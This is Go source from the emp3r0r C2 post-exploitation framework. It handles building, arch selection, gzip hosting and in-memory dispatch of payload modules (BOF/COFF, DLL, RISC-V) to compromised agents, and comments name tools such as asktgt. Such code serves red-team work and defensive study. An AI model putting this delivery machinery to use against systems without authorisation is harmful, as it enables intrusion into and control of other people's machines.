package modules

import (
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"

	"github.com/fxamacker/cbor/v2"
	"github.com/google/uuid"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/ftp"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/paths"
	c2context "github.com/jm33-m0/emp3r0r/core/internal/cc/context"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/jobs"
	"github.com/jm33-m0/emp3r0r/core/internal/def"
	"github.com/jm33-m0/emp3r0r/core/internal/live"
	"github.com/jm33-m0/emp3r0r/core/lib/crypto"
	"github.com/jm33-m0/emp3r0r/core/lib/logging"
	"github.com/jm33-m0/emp3r0r/core/lib/modconfig"
	"github.com/jm33-m0/emp3r0r/core/lib/util"
)

// dependencyHostMu serializes dependency builds and hosting so concurrent
// module runs cannot race in the shared module directory or WWWRoot.
var dependencyHostMu sync.Mutex

// moduleCustom runs a custom module as a console command; the dispatched job ID
// is not needed by the console, which tracks output through the job system.
func moduleCustom(ctx *c2context.C2Context) {
	_ = moduleCustomWithJob(ctx)
}

// moduleCustomWithJob dispatches a custom module and returns the job ID that
// carries the payload command, or "" when nothing was dispatched.
func moduleCustomWithJob(ctx *c2context.C2Context) string {
	return moduleCustomWithJobID(ctx, "")
}

// moduleCustomWithJobID dispatches a custom module under a caller-chosen job ID.
// An empty jobID generates a fresh one; a caller that supplies one (the SOCKS5
// listener uses the proxy stream token) keys the result stream itself.
func moduleCustomWithJobID(ctx *c2context.C2Context, jobID string) string {
	// We might still need live.ActiveModule for metadata like Name
	// But Options come from ctx.Flags
	if live.ActiveModule == nil {
		logging.Warningf("No module selected")
		return ""
	}
	config, ok := def.GetModule(live.ActiveModule.Name)
	if !ok {
		logging.Errorf("Config of %s does not exist", live.ActiveModule.Name)
		return ""
	}

	// Only require target for non-local modules
	if ctx.Target == nil && !config.IsLocal {
		logging.Errorf("No active agent")
		return ""
	}

	// Local C2 modules build and run on the C2; they have no agent dispatch
	// and no dependencies.
	if config.IsLocal {
		if config.Build != "" {
			logging.Infof("Building %s...", config.Name)
			out, err := build_module(config, ctx.Flags)
			if err != nil {
				logging.Errorf("Build module %s: %v", config.Name, err)
				return ""
			}
			logging.Infof("Module output:\n%s", out)
			logGeneratedPayloads(out)
		}
		logging.Infof("%s will run as a plugin on C2, no files will be executed on target", config.Name)
		return ""
	}

	// Select the payload prepared for this agent implementation: a module may
	// ship a Starlark version for Go agents and a COFF/BOF version for C agents.
	config = config.ForAgent(ctx.Target.AgentImpl)

	// where to download the module, can be from C2 or peer agents
	peerIP := getPeerIP(ctx.Flags)

	// Parameters the C2 owns (an upload stream token, a hosted file name) are
	// resolved before the invocation is packed.
	done, err := prepareModuleParameters(config, ctx.Target, ctx.Flags)
	if err != nil {
		logging.Errorf("Running %s on %s: %v", config.Name, ctx.Target.Tag, err)
		return ""
	}
	if done {
		return ""
	}

	// agent side configs
	payload_type := config.AgentConfig.Type
	invocation, err := resolveInvocation(config, ctx.Flags)
	if err != nil {
		logging.Errorf("Parsing module invocation: %v", err)
		return ""
	}

	// RVVM is the default execution path for Linux COFF modules on C agents.
	// Explicit --riscv=true is validated; explicit --riscv=false opts back
	// into native COFF execution (for BOF=1 C agents).
	useRiscv, explicitRiscv := shouldUseRiscv(ctx.Target, config, ctx.Flags)
	if useRiscv {
		if explicitRiscv {
			if !strings.EqualFold(payload_type, "coff") {
				logging.Errorf("--riscv is only supported for coff modules")
				return ""
			}
			if ctx.Target == nil {
				logging.Errorf("--riscv requires an active agent")
				return ""
			}
			if agentOS := ctx.Target.GOOS; (agentOS != "" && !strings.EqualFold(agentOS, "linux")) ||
				(agentOS == "" && def.IsWindowsPlatform(config.Platform)) {
				logging.Errorf("--riscv requires a Linux agent")
				return ""
			}
			if !isCAgent(ctx.Target) {
				logging.Errorf("--riscv requires a C agent")
				return ""
			}
		}
		if len(config.AgentConfig.Files) == 0 {
			logging.Errorf("Running %s as RISC-V: module has no payload files", config.Name)
			return ""
		}
		native := config.AgentConfig.Files[0]
		archVariants := false
		for _, f := range config.AgentConfig.Files {
			if payloadArch(f) != "" {
				archVariants = true
				break
			}
		}
		if archVariants {
			native = selectArchPayload(config.AgentConfig.Files, agentArch(ctx))
		}
		rvFile := riscvPayloadPath(native)
		rvPath := filepath.Join(config.Path, rvFile)
		needBuild := !util.IsFileExist(rvPath)
		if !needBuild && !flagEnabled(ctx.Flags["skip_rv_build"]) {
			needBuild = riscvPayloadStale(config, rvPath)
		}
		if needBuild {
			if err := buildRiscvPayload(config, ctx.Flags); err != nil {
				logging.Errorf("Running %s as RISC-V: %v", config.Name, err)
				return ""
			}
		}
		if !util.IsFileExist(rvPath) {
			logging.Errorf("Running %s as RISC-V: %s was not produced by the build (add rv_build.sh or make the Makefile emit it)", config.Name, rvFile)
			return ""
		}
		logging.Infof("Running %s as a RISC-V guest (%s)", config.Name, rvFile)
		return handleInMemoryModule(ctx, *config, "rv", invocation, peerIP, jobID, &payloadOverride{
			file:   rvFile,
			hosted: strings.ToLower(config.Name) + ".rv",
			typ:    "rv",
		}, nil)
	}

	// A previous --riscv run compiled this module's sources for RV32 in place.
	// Native execution must never reuse those objects: drop them and rebuild
	// with the host toolchain.
	repairNativePayloads(config)

	// Pre-flight every dependency this module declares before building or
	// dispatching it: each dependency is built (when it has a build step) and
	// hosted for the target agent's arch first, so a dependency failure is
	// reported for what it is instead of surfacing later as a missing payload
	// on the agent. Dependency modules are ordinary modules — today they are
	// DLL loaders and shared-library backends, but nothing here assumes that.
	var loaderDep *hostedDependency
	loaderDepName := ""
	if ctx.Target != nil && strings.EqualFold(payload_type, "coff") {
		loaderDepName = coffLoaderDependency(ctx, config.Platform)
		dep, err := ensureModuleDependencyHosted(ctx, loaderDepName)
		if err != nil {
			logging.Errorf("Running %s on %s: %v", config.Name, ctx.Target.Tag, err)
			return ""
		}
		loaderDep = &dep
	}
	if ctx.Target != nil && len(config.Dependencies) > 0 {
		for _, dep := range config.Dependencies {
			if loaderDepName != "" && strings.EqualFold(dep, loaderDepName) {
				continue
			}
			if _, err := ensureModuleDependencyHosted(ctx, dep); err != nil {
				logging.Errorf("Running %s on %s: %v", config.Name, ctx.Target.Tag, err)
				return ""
			}
		}
	}

	// Build the module on the C2. A module with a build command always rebuilds
	// before use; a precompiled suite (for example a Windows BOF collection)
	// builds its x86/x64 payloads on first use when they are missing.
	if config.Build != "" {
		logging.Infof("Building %s...", config.Name)
		out, err := build_module(config, ctx.Flags)
		if err != nil {
			logging.Errorf("Build module %s: %v", config.Name, err)
			return ""
		}
		logging.Infof("Module output:\n%s", out)
		logGeneratedPayloads(out)
	} else if util.IsFileExist(filepath.Join(config.Path, "make_all.sh")) && (moduleFilesMissing(config) || moduleFilesStale(config)) {
		out, err := rebuildMakeAllSuite(config)
		if err != nil {
			logging.Errorf("Build module %s: %v", config.Name, err)
			return ""
		}
		logging.Infof("Module output:\n%s", out)
		logGeneratedPayloads(out)
	}

	// Every agent module runs in memory; there is no on-disk/fork-and-run
	// path. handleInMemoryModule re-encodes the invocation for the agent.
	return handleInMemoryModule(ctx, *config, payload_type, invocation, peerIP, jobID, nil, loaderDep)
}

func getPeerIP(flags map[string]string) string {
	if val, ok := flags["peer"]; ok {
		return val
	}
	if val, ok := flags["download_addr"]; ok {
		return val
	}
	return ""
}

// payloadOverride replaces the payload selected from the manifest. It is used
// by the --riscv path, where the C2 hosts a recompiled RV32 object instead of
// the native BOF.
type payloadOverride struct {
	file   string
	hosted string
	typ    string
}

// flagEnabled reports whether an injected boolean option is on.
func flagEnabled(v string) bool {
	switch strings.ToLower(strings.TrimSpace(v)) {
	case "1", "true", "yes", "on":
		return true
	}
	return false
}

// flagDisabled reports whether a boolean option was explicitly set to false.
func flagDisabled(v string) bool {
	switch strings.ToLower(strings.TrimSpace(v)) {
	case "0", "false", "no", "off":
		return true
	}
	return false
}

func handleInMemoryModule(ctx *c2context.C2Context, config def.ModuleConfig, payload_type string, invocation def.ResolvedInvocation, peerIP, jobID string, override *payloadOverride, dep *hostedDependency) string {
	if len(config.AgentConfig.Files) == 0 {
		logging.Errorf("No files found for module %s in %s", config.Name, config.Path)
		return ""
	}

	// DLL loader modules (COFFLoader.x64.dll / COFFLoader.x86.dll) and
	// COFF/BOF modules (asktgt.x64.o / asktgt.x86.o) ship per-arch payloads.
	// Pick the file matching the target agent's own binary arch
	// (runtime.GOARCH). Prefer GOArch over the OS kernel Arch: a 386 agent
	// running under WoW64 on x64 Windows reports Arch "x64".
	payloadFile := config.AgentConfig.Files[0]
	moduleName, err := safeComponent(strings.ToLower(live.ActiveModule.Name))
	if err != nil {
		logging.Errorf("Module %s: %v", live.ActiveModule.Name, err)
		return ""
	}
	hostedName := moduleName
	if override != nil {
		payloadFile = override.file
		hostedName = override.hosted
		payload_type = override.typ
	} else {
		archVariants := false
		for _, f := range config.AgentConfig.Files {
			if payloadArch(f) != "" {
				archVariants = true
				break
			}
		}
		if ctx.Target != nil && archVariants &&
			(strings.EqualFold(payload_type, "dll") || strings.EqualFold(payload_type, "coff") || strings.EqualFold(payload_type, "so")) {
			arch := agentArch(ctx)
			payloadFile = selectArchPayload(config.AgentConfig.Files, arch)
			hostedName = fmt.Sprintf("%s.%s", strings.ToLower(live.ActiveModule.Name), arch)
		}
	}

	safeName, err := safeComponent(hostedName)
	if err != nil {
		logging.Errorf("Module %s: %v", config.Name, err)
		return ""
	}
	hostedName = safeName

	// Multi-file modules: host every companion file (all entries except the
	// selected payload) and tell the agent where to cache them in memfs.
	// Gated by the module's own config.json (module_files_memfs). DLL and COFF
	// modules are excluded — their extra files are per-arch alternatives, not
	// companions.
	if config.ModuleFilesMemFS && !strings.EqualFold(payload_type, "dll") && !strings.EqualFold(payload_type, "coff") {
		for _, file := range config.AgentConfig.Files {
			if file == payloadFile {
				continue
			}
			path, err := moduleFilePath(config.Path, file)
			if err != nil {
				logging.Errorf("Module %s: %v", config.Name, err)
				return ""
			}
			companion, err := hostModuleFile(live.ActiveModule.Name, file, path)
			if err != nil {
				logging.Errorf("Hosting companion file %s: %v", file, err)
				return ""
			}
			companionSize := util.FileSize(filepath.Join(paths.WWWRoot, companion.Name))
			if err := ftp.RegisterWWWDownload(companion.Name, ctx.Target.UUID, companionSize, companion.Checksum, true); err != nil {
				logging.Errorf("Module %s: companion %s: %v", config.Name, file, err)
				return ""
			}
			invocation.ModuleFiles = append(invocation.ModuleFiles, companion)
		}
	}

	invBytes, err := cbor.Marshal(invocation)
	if err != nil {
		logging.Errorf("Encoding invocation: %v", err)
		return ""
	}
	invB64 := base64.StdEncoding.EncodeToString(invBytes)

	// The agent fetches the payload by a random name that is registered for this
	// agent only, so module payloads are not addressable by name.
	hosted_file := filepath.Join(paths.WWWRoot, fmt.Sprintf("%s.gz", util.RandHexString()))
	logging.Infof("Compressing %s with gzip...", payloadFile)

	path, err := moduleFilePath(config.Path, payloadFile)
	if err != nil {
		logging.Errorf("Module %s: %v", config.Name, err)
		return ""
	}
	data, err := os.ReadFile(path)
	if err != nil {
		logging.Errorf("Reading %s: %v", path, err)
		return ""
	}
	compressedBytes, err := util.Compress(data)
	if err != nil {
		logging.Errorf("Compressing %s: %v", path, err)
		return ""
	}
	logging.Infof("Created %s archive (%s) for module '%s'", util.FormatBytes(int64(len(compressedBytes))), hosted_file, live.ActiveModule.Name)
	err = os.WriteFile(hosted_file, compressedBytes, 0o600)
	if err != nil {
		logging.Errorf("Writing %s: %v", hosted_file, err)
		return ""
	}
	fileToDownload := filepath.Base(hosted_file)
	if err := ftp.RegisterWWWDownload(fileToDownload, ctx.Target.UUID, int64(len(compressedBytes)), crypto.SHA256SumFile(hosted_file), true); err != nil {
		logging.Errorf("Module %s: %v", config.Name, err)
		return ""
	}
	cmd := fmt.Sprintf("%s --mod_name %s --type %s --file_to_download %s --checksum %s --invocation %s",
		def.C2CmdCustomModule, moduleName, payload_type, fileToDownload, crypto.SHA256SumFile(hosted_file), strconv.Quote(invB64))
	if dep != nil && dep.Checksum != "" {
		cmd += fmt.Sprintf(" --dep_checksum %s", dep.Checksum)
	}
	if peerIP != "" {
		cmd += fmt.Sprintf(" --peer %s", strconv.Quote(peerIP))
	}
	if jobID == "" {
		// Register the module run as a job so the console can list it and read
		// its output. Callers that key their own stream (the SOCKS5 listener)
		// pass a job ID and stay untouched.
		job := jobs.CreateJob(config.Name, config.Name, ctx.Target.Tag)
		if job != nil {
			jobID = job.ID
		} else {
			jobID = uuid.NewString()
		}
	}
	logging.Debugf("Sending command %s to %s", cmd, ctx.Target.Tag)
	if CmdSender == nil {
		logging.Errorf("No command sender for module %s", config.Name)
		return ""
	}
	if err := CmdSender(cmd, jobID, ctx.Target.Tag); err != nil {
		logging.Errorf("Sending command %s to %s: %v", cmd, ctx.Target.Tag, err)
		return ""
	}
	return jobID
}

func updateModuleHelp(config *def.ModuleConfig) error {
	help_map := make(map[string]*def.ModOption)
	for opt, modOption := range config.Options {
		if modOption.Desc == "" {
			return fmt.Errorf("%s config error: %s incomplete", config.Name, opt)
		}
		help_map[opt] = modOption
		if mod, ok := def.GetModule(config.Name); ok {
			// Modules map values are shared snapshots: copy, change, publish.
			cp := *mod
			cp.Options = help_map
			def.Modules.Store(config.Name, &cp)
		}
	}
	return nil
}

// resolveInvocation turns operator-supplied flag values into a fully
// resolved invocation. The implementation lives in lib/modconfig (shared
// with cmd/bofrunner); this wrapper keeps the package-local call sites.
func resolveInvocation(config *def.ModuleConfig, flags map[string]string) (def.ResolvedInvocation, error) {
	return modconfig.ResolveInvocation(config, flags)
}
